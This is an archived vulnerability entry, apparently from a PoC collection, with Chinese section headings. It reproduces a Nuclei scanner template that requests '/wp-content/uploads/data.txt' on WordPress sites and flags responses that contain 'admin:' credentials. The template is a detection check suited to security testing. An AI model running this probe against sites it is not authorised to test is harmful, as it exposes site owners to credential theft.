---
title: 'wordpress-upload-data: wordpress-upload-data'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: wordpress-upload-data
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-upload-data.yaml
biupoc_url: https://poc.biu.life/ti/u2j0LXFLRNAwwT4s8KINJGyjafkXwuicL7naqQSrrdqrUYyaT4WkfH_mURm4mMQ7N10
references:
- https://s4e.io/tools/wordpress-datatxt-information-disclosure
- https://www.scribd.com/document/750003702/nykaa
- https://codex.wordpress.org/Uploading_Files
- https://wordpress.org/plugins/wp-file-upload/
- https://www.wpbeginner.com/showcase/6-best-file-upload-plugins-for-wordpress-free-paid/
---

# wordpress-upload-data: wordpress-upload-data

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u2j0LXFLRNAwwT4s8KINJGyjafkXwuicL7naqQSrrdqrUYyaT4WkfH_mURm4mMQ7N10) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wordpress-upload-data
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The remote WordPress installation contains a file 'data.txt' under the '/wp-content/uploads/' folder that has sensitive information inside it.

## PoC

```yaml
id: wordpress-upload-data

info:
  name: wordpress-upload-data
  author: pussycat0x
  severity: medium
  description: The remote WordPress installation contains a file 'data.txt' under the '/wp-content/uploads/' folder that has sensitive information inside it.
  reference:
    - https://www.exploit-db.com/ghdb/7040
  metadata:
    max-request: 1
  tags: wordpress,listing,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/uploads/data.txt"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "admin:"

      - type: word
        part: header
        words:
          - "text/plain"

      - type: status
        status:
          - 200
# digest: 490a004630440220432e37581c1a3606b5d121414234742f90edaf33014d1d19a8f3a242f501369c02203eb22ac0606210d97a7a3e5242cf7be9ea389f238344f052caf9324e70d32a3f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-upload-data-wordpress-upload-data.yaml`](../../pocs/2025/2025_wordpress-upload-data-wordpress-upload-data.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-upload-data.yaml
- https://s4e.io/tools/wordpress-datatxt-information-disclosure
- https://www.scribd.com/document/750003702/nykaa
- https://codex.wordpress.org/Uploading_Files
- https://wordpress.org/plugins/wp-file-upload/
- https://www.wpbeginner.com/showcase/6-best-file-upload-plugins-for-wordpress-free-paid/
